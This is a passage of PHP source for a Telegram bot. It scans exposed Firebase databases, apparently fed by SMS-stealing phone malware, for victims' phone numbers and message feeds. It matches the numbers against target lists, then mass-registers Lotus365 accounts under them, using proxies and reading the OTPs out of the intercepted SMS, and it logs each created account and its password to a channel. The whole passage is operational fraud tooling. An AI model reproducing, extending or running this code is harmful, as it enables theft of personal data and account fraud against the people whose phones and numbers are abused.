        if (is_array($v)) {
            collectPhonesFromAnyData($v, $outSet, $depth + 1);
        } elseif (is_string($v) || is_numeric($v)) {
            $sv = (string)$v;
            if (preg_match_all('/(?:\+91|91|0)?([6-9]\d{9})/', $sv, $m)) {
                foreach ($m[1] as $raw) {
                    $p = cleanPhone($raw);
                    if ($p) $outSet[$p] = true;
                }
            }
        }
    }
}

/**
 * Deeply scans a single Firebase URL across /clients.json, /devices.json, /messages, and root/users/otp/sms nodes
 * Returns ['ok' => bool, 'phones' => [phone => true], 'cids' => [phone => cid]]
 */
function scanSingleFirebaseThorough($baseUrl, array $targetPhoneSet, $timeout = 3) {
    $base = rtrim($baseUrl, '/');
    $foundPhones = [];
    $phoneCid = [];
    $anyOk = false;

    // Step A: Fetch clients.json and devices.json in parallel
    $nodeUrls = [
        'clients' => $base . '/clients.json',
        'devices' => $base . '/devices.json',
    ];
    $nodeRes = multiGetJson($nodeUrls, $timeout, 2);

    $cidsToCheckMsgs = [];
    foreach (['clients', 'devices'] as $nodeName) {
        $d = $nodeRes[$nodeName] ?? null;
        if (is_array($d)) {
            $anyOk = true;
            $set = [];
            collectPhonesFromAnyData($d, $set);
            foreach ($set as $ph => $_) {
                if (isset($targetPhoneSet[$ph])) {
                    $foundPhones[$ph] = true;
                }
            }
            foreach ($d as $cid => $info) {
                if (!is_array($info)) continue;
                $cidsToCheckMsgs[(string)$cid] = true;
                foreach (['mobNo','mob_no','mobile','phoneNumber','phone','number'] as $f) {
                    $p = cleanPhone($info[$f] ?? '');
                    if ($p && isset($targetPhoneSet[$p])) {
                        $foundPhones[$p] = true;
                        $phoneCid[$p] = (string)$cid;
                    }
                }
            }
        }
    }

    // Step B: Check messages/<cid>.json for candidate clients if not all target phones found yet
    if (!empty($cidsToCheckMsgs) && count($foundPhones) < count($targetPhoneSet)) {
        $msgUrls = [];
        $cidList = array_slice(array_keys($cidsToCheckMsgs), 0, 80);
        foreach ($cidList as $cid) {
            $msgUrls[$cid] = $base . '/messages/' . rawurlencode($cid) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
        }
        $msgRes = multiGetJson($msgUrls, $timeout, 40);
        foreach ($msgRes as $cid => $msgs) {
            if (!is_array($msgs)) continue;
            $anyOk = true;
            $set = [];
            collectPhonesFromAnyData($msgs, $set);
            foreach ($set as $ph => $_) {
                if (isset($targetPhoneSet[$ph])) {
                    $foundPhones[$ph] = true;
                    if (!isset($phoneCid[$ph])) $phoneCid[$ph] = (string)$cid;
                }
            }
        }
    }

    // Step C: Fallback shallow/root scan if nothing found yet (covers custom Firebase paths like /users, /otp, /logs, or root)
    if (empty($foundPhones)) {
        $rootRes = fbGet($base . '.json', $timeout);
        if (is_array($rootRes)) {
            $anyOk = true;
            $set = [];
            collectPhonesFromAnyData($rootRes, $set, 0);
            foreach ($set as $ph => $_) {
                if (isset($targetPhoneSet[$ph])) {
                    $foundPhones[$ph] = true;
                }
            }
        }
    }

    return [
        'ok' => $anyOk,
        'phones' => $foundPhones,
        'cids' => $phoneCid,
    ];
}

function runBulkNumbersFirebaseMatchScan($uid, $chat_id, array $phones, array $urls) {
    $totalUrls = count($urls);
    $totalPhones = count($phones);
    $targetSet = [];
    foreach ($phones as $p) $targetSet[$p] = true;

    // phone => [url1, url2, ...]
    $numberToFirebases = [];
    foreach ($phones as $p) $numberToFirebases[$p] = [];

    $matchedFirebasesCount = 0;
    $workingFirebasesCount = 0;
    $scannedUrls = 0;
    $startTime = time();
    $lastEdit = 0.0;

    $progMsg = send_premium($chat_id, [
        ['🔥', null], [" LIVE SCANNING {$totalUrls} FIREBASE URLs... [⏱ 00:00]\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📱', null], [" TARGET NUMBERS: {$totalPhones}\n", null],
        ['📌', null], [" SCANNED URLs: 0/{$totalUrls}\n", null],
        ['🟢', null], [" REACHABLE FB: 0\n", null],
        ['🎯', null], [" MATCHED NUMBERS: 0/{$totalPhones}", null],
    ], cancelKeyboard());
    $progMsgId = $progMsg['result']['message_id'] ?? null;

    foreach (array_chunk($urls, FB_MATCH_CONCURRENCY, true) as $chunk) {
        $st = getState($uid);
        if (!empty($st['cancelled'])) break;

        // Stage 1: Fast parallel fetch of clients.json and devices.json across the chunk
        $clientsBatchUrls = [];
        $devicesBatchUrls = [];
        foreach ($chunk as $idx => $u) {
            $base = rtrim($u, '/');
            $clientsBatchUrls[$idx] = $base . '/clients.json';
            $devicesBatchUrls[$idx] = $base . '/devices.json';
        }

        $clientsBatch = multiGetJson($clientsBatchUrls, 2, FB_MATCH_CONCURRENCY);
        $devicesBatch = multiGetJson($devicesBatchUrls, 2, FB_MATCH_CONCURRENCY);

        $chunkHits = [];
        $needDeepIndices = [];

        foreach ($chunk as $idx => $u) {
            $scannedUrls++;
            $cData = $clientsBatch[$idx] ?? null;
            $dData = $devicesBatch[$idx] ?? null;

            $reachable = (is_array($cData) || is_array($dData));
            if ($reachable) $workingFirebasesCount++;

            $foundInThisUrl = [];
            if (is_array($cData)) {
                $s = [];
                collectPhonesFromAnyData($cData, $s);
                foreach ($s as $ph => $_) {
                    if (isset($targetSet[$ph])) $foundInThisUrl[$ph] = true;
                }
            }
            if (is_array($dData)) {
                $s = [];
                collectPhonesFromAnyData($dData, $s);
                foreach ($s as $ph => $_) {
                    if (isset($targetSet[$ph])) $foundInThisUrl[$ph] = true;
                }
            }

            if (!empty($foundInThisUrl)) {
                $chunkHits[$idx] = $foundInThisUrl;
            } elseif ($reachable) {
                $needDeepIndices[$idx] = $u;
            }
        }

        // Stage 2: For reachable Firebases where clients/devices didn't directly expose target numbers, inspect messages/<cid>.json
        if (!empty($needDeepIndices)) {
            $msgQueryMap = [];
            foreach ($needDeepIndices as $idx => $u) {
                $base = rtrim($u, '/');
                $cids = [];
                if (is_array($clientsBatch[$idx] ?? null)) {
                    foreach (array_slice(array_keys($clientsBatch[$idx]), 0, 30) as $cid) $cids[(string)$cid] = true;
                }
                if (is_array($devicesBatch[$idx] ?? null)) {
                    foreach (array_slice(array_keys($devicesBatch[$idx]), 0, 30) as $cid) $cids[(string)$cid] = true;
                }
                foreach (array_keys($cids) as $cid) {
                    $msgQueryMap[$idx . ':::' . $cid] = $base . '/messages/' . rawurlencode($cid) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
                }
            }

            if (!empty($msgQueryMap)) {
                $msgsBatch = multiGetJson($msgQueryMap, 2, 100);
                foreach ($msgsBatch as $compKey => $msgs) {
                    if (!is_array($msgs)) continue;
                    [$idxStr] = explode(':::', $compKey, 2);
                    $idx = (int)$idxStr;
                    $s = [];
                    collectPhonesFromAnyData($msgs, $s);
                    foreach ($s as $ph => $_) {
                        if (isset($targetSet[$ph])) {
                            if (!isset($chunkHits[$idx])) $chunkHits[$idx] = [];
                            $chunkHits[$idx][$ph] = true;
                        }
                    }
                }
            }
        }

        // Record all hits from this chunk
        foreach ($chunkHits as $idx => $hitSet) {
            $u = $chunk[$idx];
            $matchedFirebasesCount++;
            foreach (array_keys($hitSet) as $ph) {
                if (!in_array($u, $numberToFirebases[$ph], true)) {
                    $numberToFirebases[$ph][] = $u;
                }
            }
        }

        $matchedNumsCount = 0;
        foreach ($numberToFirebases as $fbs) {
            if (!empty($fbs)) $matchedNumsCount++;
        }

        $nowF = microtime(true);
        if ($progMsgId && (($nowF - $lastEdit) >= PROGRESS_INTERVAL || $scannedUrls >= $totalUrls)) {
            $lastEdit = $nowF;
            $elapsed = max(0, time() - $startTime);
            $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);
            edit_premium($chat_id, $progMsgId, [
                ['🔥', null], [" LIVE SCANNING {$totalUrls} FIREBASE URLs... [⏱ $timerStr]\n\n", null],
                ["━━━━━━━━━━━━━━━━━━\n", null],
                ['📱', null], [" TARGET NUMBERS: {$totalPhones}\n", null],
                ['📌', null], [" SCANNED URLs: {$scannedUrls}/{$totalUrls}\n", null],
                ['🟢', null], [" REACHABLE FB: {$workingFirebasesCount}\n", null],
                ['🎯', null], [" MATCHED NUMBERS: {$matchedNumsCount}/{$totalPhones}", null],
            ], cancelKeyboard());
        }
    }

    if ($progMsgId) {
        @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $progMsgId]);
    }

    $matchedLines = [];
    $notFoundPhones = [];
    foreach ($phones as $ph) {
        $fbs = $numberToFirebases[$ph] ?? [];
        if (!empty($fbs)) {
            $matchedLines[] = $ph . ' -> ' . implode(' | ', $fbs);
        } else {
            $notFoundPhones[] = $ph;
        }
    }

    $matchedCount = count($matchedLines);
    $notFoundCount = count($notFoundPhones);

    if ($matchedCount > 0) {
        $matchFile = DATA_DIR . '/fb_matched_' . $uid . '_' . time() . '.txt';
        file_put_contents($matchFile, implode("\n", $matchedLines) . "\n");
        sendDocument($chat_id, $matchFile, "🎯 <b>Numbers Found in Firebase ({$matchedCount}/{$totalPhones})</b>\nFormat: <code>number -> firebase_url</code>");
        @unlink($matchFile);
    }

    if ($notFoundCount > 0) {
        $missFile = DATA_DIR . '/fb_notfound_' . $uid . '_' . time() . '.txt';
        file_put_contents($missFile, implode("\n", $notFoundPhones) . "\n");
        sendDocument($chat_id, $missFile, "❌ <b>Numbers Not Found in Scanned Firebases ({$notFoundCount})</b>");
        @unlink($missFile);
    }

    $previewParts = [
        ['🎯', null], [" FIREBASE NUMBER SCAN COMPLETE!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📱', null], [" TOTAL NUMBERS: {$totalPhones}\n", null],
        ['🔥', null], [" FIREBASE SCANNED: {$scannedUrls}/{$totalUrls}\n", null],
        ['🟢', null], [" REACHABLE FB: {$workingFirebasesCount}\n", null],
        ['✅', null], [" FOUND IN FIREBASE: {$matchedCount}\n", null],
        ['❌', null], [" NOT FOUND: {$notFoundCount}\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
    ];

    if ($matchedCount > 0) {
        $previewParts[] = ["MATCHED NUMBERS:\n", null];
        foreach (array_slice($matchedLines, 0, 20) as $mLine) {
            $previewParts[] = ["• ", null];
            $previewParts[] = [$mLine . "\n", null];
        }
        if ($matchedCount > 20) {
            $previewParts[] = ["... AUR " . ($matchedCount - 20) . " MATCHES FILE ME HAIN.\n", null];
        }
    } else {
        $previewParts[] = ["KISI BHI FIREBASE ME YE NUMBERS NAHI MILE.", null];
    }

    send_premium($chat_id, $previewParts, mainMenuKeyboard($uid));
}

/* ================= FIREBASE TO REGISTER FLOW (EXACT PENDING -> OTP SENDING -> OTP SENT -> SUCCESS) ================= */

function normalizeFirebase($url) {
    if (!$url) return null;
    $u = trim((string)$url, " \t\n\r\0\x0B\"',;[]()");
    if ($u === '') return null;
    if (!preg_match('#^https?://#i', $u)) {
        if (strpos($u, 'firebaseio.com') !== false || strpos($u, 'firebasedatabase.app') !== false) {
            $u = 'https://' . $u;
        } else {
            return null;
        }
    }
    if (strpos($u, 'firebaseio.com') === false && strpos($u, 'firebasedatabase.app') === false) return null;
    $u = rtrim($u, '/');
    while (substr($u, -5) === '.json') $u = rtrim(substr($u, 0, -5), '/');
    return $u;
}

function extractFirebaseUrlsFromText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    if (preg_match_all('#https?://[^\s"\'<>\]\)]+#i', $text, $m)) {
        foreach ($m[0] as $rawUrl) {
            $norm = normalizeFirebase($rawUrl);
            if ($norm) $found[$norm] = true;
        }
    }
    foreach (preg_split('/[\s,;]+/', $text) as $tok) {
        $norm = normalizeFirebase($tok);
        if ($norm) $found[$norm] = true;
    }
    return array_keys($found);
}

function extractFirebaseUrlsFromFile($fileId) {
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) return null;
    return extractFirebaseUrlsFromText($content);
}

function fbGet($url, $timeout = 6) {
    $ch = curl_init($url);
    curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER=>true, CURLOPT_TIMEOUT=>$timeout, CURLOPT_CONNECTTIMEOUT=>3, CURLOPT_ENCODING=>'', CURLOPT_SSL_VERIFYPEER=>false]);
    $r = curl_exec($ch); $code = curl_getinfo($ch, CURLINFO_HTTP_CODE); curl_close($ch);
    if ($code != 200 || !$r || $r === 'null') return null;
    return json_decode($r, true);
}

function multiGetJson($urls, $timeout = 6, $batchSize = BATCH_SIZE) {
    if (empty($urls)) return [];
    $out = [];
    $bs = max(1, (int)$batchSize);
    foreach (array_chunk($urls, $bs, true) as $chunk) {
        $mh = curl_multi_init(); $hs = [];
        foreach ($chunk as $k => $u) {
            $c = curl_init($u);
            curl_setopt_array($c, [CURLOPT_RETURNTRANSFER=>true, CURLOPT_TIMEOUT=>$timeout, CURLOPT_CONNECTTIMEOUT=>2, CURLOPT_ENCODING=>'', CURLOPT_SSL_VERIFYPEER=>false]);
            curl_multi_add_handle($mh, $c); $hs[$k] = $c;
        }
        $active = null;
        do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);
        foreach ($hs as $k => $c) {
            $code = curl_getinfo($c, CURLINFO_HTTP_CODE); $b = curl_multi_getcontent($c);
            $out[$k] = ($code==200 && $b && $b !== 'null') ? json_decode($b, true) : null;
            curl_multi_remove_handle($mh, $c); curl_close($c);
        }
        curl_multi_close($mh);
    }
    return $out;
}

function parseDevicesFromNodeData($data) {
    $res = ['ok' => false, 'total' => 0, 'online' => 0, 'onlineDevices' => []];
    if (!is_array($data)) return $res;
    $res['ok'] = true;
    $res['total'] = count($data);
    foreach ($data as $cid => $info) {
        if (!is_array($info)) continue;
        $st = $info['status'] ?? null;
        if (!($st === true || in_array(strtolower((string)$st), ['true','1','online','active','on']))) continue;
        $res['online']++;
        $phone = null;
        foreach (['mobNo','mob_no','mobile','phoneNumber','phone'] as $f) {
            $phone = cleanPhone($info[$f] ?? '');
            if ($phone) break;
        }
        $res['onlineDevices'][(string)$cid] = ['phone'=>$phone, 'name'=>$info['modelName'] ?? $info['model'] ?? $cid];
    }
    return $res;
}

function fastBatchScanFirebases($urls, $timeout = 2, $concurrency = FB_SCAN_CONCURRENCY) {
    $results = [];
    if (empty($urls)) return $results;

    $clientUrls = [];
    foreach ($urls as $idx => $u) $clientUrls[$idx] = rtrim($u, '/') . '/clients.json';
    $clientsRes = multiGetJson($clientUrls, $timeout, $concurrency);

    $needDevicesUrls = [];
    foreach ($urls as $idx => $u) {
        $parsed = parseDevicesFromNodeData($clientsRes[$idx] ?? null);
        if (!empty($parsed['onlineDevices'])) {
            $results[$idx] = ['ok'=>true, 'onlineDevices'=>$parsed['onlineDevices']];
        } else {
            $needDevicesUrls[$idx] = rtrim($u, '/') . '/devices.json';
        }
    }

    if (!empty($needDevicesUrls)) {
        $devicesRes = multiGetJson($needDevicesUrls, $timeout, $concurrency);
        foreach ($needDevicesUrls as $idx => $du) {
            $parsed = parseDevicesFromNodeData($devicesRes[$idx] ?? null);
            $results[$idx] = [
                'ok' => $parsed['ok'] || !empty($clientsRes[$idx]),
                'onlineDevices' => $parsed['onlineDevices']
            ];
        }
    }

    $missingPhoneMap = [];
    foreach ($results as $idx => $r) {
        if (empty($r['onlineDevices'])) continue;
        $base = rtrim($urls[$idx], '/');
        foreach ($r['onlineDevices'] as $cid => $d) {
            if (empty($d['phone'])) {
                $missingPhoneMap[$idx . ':::' . $cid] = $base . '/messages/' . rawurlencode($cid) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
            }
        }
    }

    if (!empty($missingPhoneMap)) {
        $msgsBatch = multiGetJson($missingPhoneMap, $timeout, BATCH_SIZE);
        foreach ($msgsBatch as $compositeKey => $msgs) {
            if (!is_array($msgs)) continue;
            [$idxStr, $cid] = explode(':::', $compositeKey, 2);
            $idx = (int)$idxStr;
            $ext = extractPhoneFromMsgs($msgs);
            if ($ext && isset($results[$idx]['onlineDevices'][$cid])) {
                $results[$idx]['onlineDevices'][$cid]['phone'] = $ext;
            }
        }
    }

    $final = [];
    foreach ($urls as $idx => $u) {
        $devs = [];
        foreach ($results[$idx]['onlineDevices'] ?? [] as $cid => $d) {
            if (!empty($d['phone'])) {
                $devs[$cid] = ['phone' => $d['phone'], 'name' => $d['name']];
            }
        }
        $final[$idx] = [
            'ok' => !empty($results[$idx]['ok']),
            'devices' => $devs
        ];
    }
    return $final;
}

function computePages($total) {
    $pages = [];
    for ($i=0; $i<$total; $i+=PAGE_SIZE) $pages[] = [$i, min($i+PAGE_SIZE, $total)];
    return empty($pages) ? [[0,0]] : $pages;
}

function getTerminalState($uid) { return loadJson('terminal_' . $uid . '.json', null); }
function setTerminalState($uid, $s) { saveJson('terminal_' . $uid . '.json', $s); }
function getUserManualPage($uid) { return loadJson('userpage_' . $uid . '.json', ['page'=>0,'set_at'=>0]); }
function setUserManualPage($uid, $pg) { saveJson('userpage_' . $uid . '.json', ['page'=>(int)$pg,'set_at'=>time()]); }
function clearUserManualPage($uid) { @unlink(DATA_DIR . '/userpage_' . $uid . '.json'); }

function pickDisplayPage($state, $uid) {
    $total = $state['total'] ?? 0;
    $totalPages = count(computePages($total));
    if ($totalPages <= 1) return 0;
    $up = getUserManualPage($uid);
    if (!empty($up['set_at'])) return max(0, min($totalPages-1, (int)$up['page']));
    return max(0, min($totalPages-1, (int)($state['current_page'] ?? 0)));
}

function terminalParts($state, $pageIdx, $final = false) {
    $parts = [];
    $devices = $state['devices'] ?? [];
    $total = $state['total'] ?? 0; $done = $state['done'] ?? 0;
    $success = $state['success'] ?? 0; $failed = $state['failed'] ?? 0;
    $cancelled = !empty($state['cancelled']);
    $pages = computePages($total); $totalPages = count($pages);
    $pageIdx = max(0, min($totalPages-1, $pageIdx));
    [$start, $end] = $pages[$pageIdx];
    $pNum = $pageIdx + 1;

    $startedAt = $state['started_at'] ?? time();
    $elapsed = max(0, time() - $startedAt);
    $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);

    $parts[] = ['🤖', null];
    $parts[] = [" LOTUS365 AUTO REGISTER [⏱ $timerStr] — PAGE $pNum/$totalPages\n", null];
    $parts[] = ["━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📊', null];  $parts[] = [" TOTAL: $total/UNLIMITED | ", null];
    $parts[] = ['✅', null]; $parts[] = [" SUCCESS: $success | ", null];
    $parts[] = ['❌', null];  $parts[] = [" FAILED: $failed\n\n", null];

    for ($i=$start; $i<$end; $i++) {
        $d = $devices[$i] ?? null; if (!$d) continue;
        $phone = $d['phone'] ?? 'N/A'; $st = $d['status'] ?? 'pending';
        $parts[] = ['⭐', null];
        $parts[] = [" $phone ", null];

        if ($st === 'completed') {
            $parts[] = ['✅', null];
            $parts[] = [" SUCCESS\n", null];
        } elseif ($st === 'sending_otp') {
            $parts[] = ['⏳', null];
            $parts[] = [" OTP SENDING\n", null];
        } elseif ($st === 'waiting_otp' || $st === 'otp_sent') {
            $parts[] = ['📨', null];
            $parts[] = [" OTP SENT\n", null];
        } elseif ($st === 'otp_found' || $st === 'registering') {
            $parts[] = ['📨', null];
            $parts[] = [" OTP SENT\n", null];
        } elseif ($st === 'failed') {
            $parts[] = ['❌', null];
            $parts[] = [" " . ($d['error'] ?? 'FAILED') . "\n", null];
        } else {
            $parts[] = ['⏳', null];
            $parts[] = [" PENDING\n", null];
        }
    }
    $parts[] = ["\n━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📈', null];
    $parts[] = [" PROGRESS: $done/$total | PAGE: $pNum/$totalPages\n", null];
    $parts[] = ['🏁', null];
    $parts[] = [$cancelled ? " CANCELLED\n" : ($final ? " COMPLETE\n" : " RUNNING...\n"), null];
    return $parts;
}

function terminalKeyboard($pageIdx, $totalPages, $final = false) {
    $rows = [];
    if ($totalPages > 1) {
        $nav = [];
        if ($pageIdx > 0) $nav[] = ['text'=>math_font('PREV'),'callback_data'=>'term_page:' . ($pageIdx-1),'style'=>'primary'];
        if ($pageIdx < $totalPages-1) $nav[] = ['text'=>math_font('NEXT'),'callback_data'=>'term_page:' . ($pageIdx+1),'style'=>'primary'];
        if ($nav) $rows[] = $nav;
    }
    if (!$final) $rows[] = [['text'=>math_font('CANCEL'),'callback_data'=>'term_cancel','style'=>'danger']];
    return $rows ? ['inline_keyboard'=>$rows] : null;
}

function renderTerminal($uid, $final = false, $force = false) {
    static $last = 0.0;
    if (!$final && !$force && (microtime(true)-$last) < PROGRESS_INTERVAL) return;
    $last = microtime(true);
    $s = getTerminalState($uid); if (!$s || empty($s['msg_id'])) return;
    $pg = pickDisplayPage($s, $uid);
    $s['current_page'] = $pg; setTerminalState($uid, $s);
    $totalPages = count(computePages($s['total'] ?? 0));
    $parts = terminalParts($s, $pg, $final || !empty($s['completed']) || !empty($s['cancelled']));
    $kb = terminalKeyboard($pg, $totalPages, $final || !empty($s['completed']) || !empty($s['cancelled']));
    edit_premium($s['chat_id'], $s['msg_id'], $parts, $kb);
}

function logToChannel($text) {
    if (!LOG_CHAT) return;
    tg('sendMessage', ['chat_id'=>LOG_CHAT,'text'=>$text,'parse_mode'=>'HTML']);
}

function logAccount($phone, $userId, $uid, $password = '', $proxyLabel = 'DIRECT') {
    if (!LOG_CHAT) return;
    $u = getUser($uid) ?: [];
    $name = htmlspecialchars($u['name'] ?? 'User', ENT_QUOTES, 'UTF-8');
    $uname = !empty($u['username']) ? '@' . htmlspecialchars($u['username'], ENT_QUOTES, 'UTF-8') : 'N/A';
    logToChannel("🎉 <b>LOTUS365 ACCOUNT CREATED</b>\n\n"
       . "📱 <b>PHONE:</b> <code>$phone</code>\n"
       . "🔑 <b>PASS:</b> <code>" . htmlspecialchars($password, ENT_QUOTES, 'UTF-8') . "</code>\n"
       . "🌐 <b>IP:</b> <code>" . htmlspecialchars($proxyLabel, ENT_QUOTES, 'UTF-8') . "</code>\n"
       . "🆔 <b>USER ID:</b> <code>$userId</code>\n\n"
       . "👤 <b>NAME:</b> $name\n"
       . "🏷 <b>USERNAME:</b> $uname\n"
       . "🆔 <b>TELEGRAM ID:</b> <code>$uid</code>");
}

function saveFirebaseUrl($url) {
    $p = DATA_DIR . '/firebase.txt';
    $existing = file_exists($p) ? array_map('trim', file($p)) : [];
    if (in_array($url, $existing)) return false;
    file_put_contents($p, $url . "\n", FILE_APPEND|LOCK_EX);
    return true;
}

function spawnWorker($uid, $chat_id, $urls, $scan_msg_id = null) {
    $payload = json_encode([
        'uid'=>(int)$uid,'chat_id'=>(int)$chat_id,
        'urls'=>(array)$urls,'scan_msg_id'=>$scan_msg_id,'ts'=>time(),
    ], JSON_UNESCAPED_SLASHES);
    $token = hash_hmac('sha256', $payload, WORKER_SECRET);
    $worker = __DIR__ . '/worker.php';
    $dis = array_map('trim', explode(',', (string)ini_get('disable_functions')));

    if (function_exists('exec') && !in_array('exec', $dis)) {
        @exec('nohup php ' . escapeshellarg($worker) . ' ' . escapeshellarg(base64_encode($payload)) . ' ' . escapeshellarg($token) . ' > /dev/null 2>&1 &');
        return true;
    }
    if (function_exists('popen') && !in_array('popen', $dis)) {
        $h = @popen('php ' . escapeshellarg($worker) . ' ' . escapeshellarg(base64_encode($payload)) . ' ' . escapeshellarg($token) . ' > /dev/null 2>&1 &', 'r');
        if ($h) { @pclose($h); return true; }
    }
    $scheme = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
    $host = $_SERVER['HTTP_HOST'] ?? 'localhost';
    $dir = rtrim(str_replace('\\','/', dirname($_SERVER['SCRIPT_NAME'] ?? '/bot.php')), '/');
    $wurl = $scheme . '://' . $host . $dir . '/worker.php';
    $ch = curl_init($wurl);
    curl_setopt_array($ch, [
        CURLOPT_POST=>true, CURLOPT_POSTFIELDS=>$payload,
        CURLOPT_HTTPHEADER=>['Content-Type: application/json','X-Worker-Token: ' . $token,'Connection: close'],
        CURLOPT_RETURNTRANSFER=>true, CURLOPT_TIMEOUT_MS=>700,
        CURLOPT_CONNECTTIMEOUT_MS=>300, CURLOPT_SSL_VERIFYPEER=>false,
        CURLOPT_FORBID_REUSE=>true, CURLOPT_FRESH_CONNECT=>true,
    ]);
    $ok = @curl_exec($ch); $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE); @curl_close($ch);
    return ($ok !== false && $code >= 200 && $code < 500);
}

function runAutoFlow($uid, $chat_id, $urls, $scan_msg_id = null) {
    clearUserManualPage($uid);
    $activePass = getUserCustomPassword($uid);
    if ($activePass === '') {
        if ($scan_msg_id) @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
        send_premium($chat_id, [['❌', null], [' PEHLE CUSTOM PASSWORD SET KAREIN (ACC -> CUSTOM PASS).', null]], mainMenuKeyboard($uid));
        return;
    }

    $start_time = time();
    $all_devices = [];
    $failed_count = 0;
    $working_urls = [];
    $totalUrls = count($urls);
    $scannedCount = 0;
    $lastEdit = 0.0;

    foreach (array_chunk($urls, FB_SCAN_CONCURRENCY, true) as $batchUrls) {
        $st = getTerminalState($uid);
        if (!empty($st['cancelled'])) break;

        $batchRes = fastBatchScanFirebases($batchUrls, 2, FB_SCAN_CONCURRENCY);
        foreach ($batchUrls as $idx => $url) {
            $scannedCount++;
            $scan = $batchRes[$idx] ?? ['ok'=>false, 'devices'=>[]];
            if (!empty($scan['ok'])) {
                $working_urls[] = $url;
                saveFirebaseUrl($url);
                foreach ($scan['devices'] as $cid => $d) {
                    $d['base_url'] = $url;
                    $all_devices[$url . ':::' . $cid] = $d;
                }
            } else {
                $failed_count++;
            }
        }

        $nowF = microtime(true);
        if ($scan_msg_id && (($nowF - $lastEdit) >= 1.2 || $scannedCount >= $totalUrls)) {
            $lastEdit = $nowF;
            $elapsedScan = max(0, time() - $start_time);
            $lastUrl = end($batchUrls);
            $host = parse_url((string)$lastUrl, PHP_URL_HOST) ?: (string)$lastUrl;
            edit_premium($chat_id, $scan_msg_id, [
                ['🔍', null], [" FAST SCANNING FIREBASE...\n\n", null],
                ["📌 URL: {$scannedCount}/{$totalUrls} | ⏱ {$elapsedScan}s\n\n", null],
                ["🔗 BATCH: <code>" . substr($host, 0, 28) . "</code>\n", null],
                ["🟢 WORKING: " . count($working_urls) . " | 🔴 FAILED: {$failed_count}", null]
            ]);
        }
    }

    if ($scan_msg_id) {
        edit_premium($chat_id, $scan_msg_id, [
            ['✅', null], [" SCAN COMPLETE!\n\n", null],
            ["🟢 WORKING: " . count($working_urls) . "\n", null],
            ["🔴 FAILED: {$failed_count}\n\n", null],
            ["⏳ STARTING OTP & REGISTRATION...", null]
        ]);
        sleep(1);
        tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
    }

    if (empty($all_devices)) {
        send_premium($chat_id, [['❌', null], [' NO VALID DEVICES FOUND IN ANY FIREBASE', null]], mainMenuKeyboard($uid));
        return;
    }

    $devices = [];
    $alreadyDone = 0;
    foreach ($all_devices as $cid => $d) {
        if (!isPhoneRegistered($uid, $d['phone'])) $devices[$cid] = $d;
        else $alreadyDone++;
    }

    $total = count($devices);
    if ($total === 0) {
        if ($alreadyDone > 0) send_premium($chat_id, [['⭐', null], [" NO NEW DEVICES FOUND (ALL ALREADY REGISTERED)", null]], mainMenuKeyboard($uid));
        else send_premium($chat_id, [['❌', null], [" NO VALID PHONE NUMBERS FOUND", null]], mainMenuKeyboard($uid));
        return;
    }

    if (MAX_DEVICES_PER_RUN > 0) {
        $devices = array_slice($devices, 0, MAX_DEVICES_PER_RUN, true);
    }
    $list = [];
    $devIdx = 0;
    foreach ($devices as $cid => $d) {
        $cleanCid = strpos((string)$cid, ':::') !== false ? substr((string)$cid, strpos((string)$cid, ':::') + 3) : (string)$cid;
        $list[] = [
            'cid'=>$cleanCid,'phone'=>$d['phone'],'name'=>$d['name']??$cleanCid,'base_url'=>$d['base_url'],
            'proxy'=>getNextProxyFromPool($devIdx),'status'=>'pending','userid'=>'','error'=>'','otp'=>'','baseline'=>[]
        ];
        $devIdx++;
    }
    $totalPages = count(computePages(count($list)));

    $term = [
        'chat_id'=>$chat_id,'uid'=>$uid,'url'=>implode(',', array_slice($working_urls, 0, 50)),
        'total'=>count($list),'current_page'=>0,
        'done'=>0,'success'=>0,'failed'=>0,'devices'=>$list,'msg_id'=>null,
        'cancelled'=>false,'completed'=>false,'started_at'=>time(),
    ];
    $res = send_premium($chat_id, terminalParts($term, 0, false), terminalKeyboard(0, $totalPages, false));
    if (!empty($res['ok'])) $term['msg_id'] = $res['result']['message_id'];
    setTerminalState($uid, $term);

    $baselineUrls = [];
    foreach ($term['devices'] as $i => $dev) {
        $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
        $baselineUrls[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
    }
    $baselineRaw = multiGetJson($baselineUrls, 5);
    foreach ($baselineRaw as $i => $msgs) {
        if (is_array($msgs)) $term['devices'][$i]['baseline'] = array_map('strval', array_keys($msgs));
    }
    setTerminalState($uid, $term);

    $pending_otp = [];
    foreach ($term['devices'] as $i => $dev) {
        $term['devices'][$i]['status'] = 'sending_otp';
        $pending_otp[$i] = 1;
    }
    setTerminalState($uid, $term);
    renderTerminal($uid, false, true);

    for ($try = 1; $try <= 5; $try++) {
        if (empty($pending_otp)) break;
        $still_pending = [];
        foreach (array_chunk($pending_otp, BATCH_SIZE, true) as $chunk) {
            $mh = curl_multi_init(); $hs = [];
            foreach ($chunk as $i => $attempt) {
                $hs[$i] = buildLotusSendOtpHandle($term['devices'][$i]['phone'], $term['devices'][$i]['proxy'] ?? null);
                curl_multi_add_handle($mh, $hs[$i]);
            }

            $active = null;
